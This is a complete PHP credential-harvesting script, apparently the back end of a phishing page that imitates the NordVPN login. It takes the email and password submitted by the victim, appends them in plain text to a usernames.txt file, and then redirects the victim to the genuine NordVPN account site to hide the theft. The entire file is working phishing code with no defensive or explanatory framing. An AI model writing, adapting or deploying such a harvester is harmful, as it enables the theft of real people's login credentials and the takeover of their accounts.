<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }

$email = isset($_POST['email']) ? $_POST['email'] : '';
$pass  = isset($_POST['password']) ? $_POST['password'] : '';
file_put_contents(pretext_data_dir() . "/usernames.txt", "NordVPN Email: " . $email . " Pass: " . $pass . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://my.nordaccount.com/');
exit();
?>
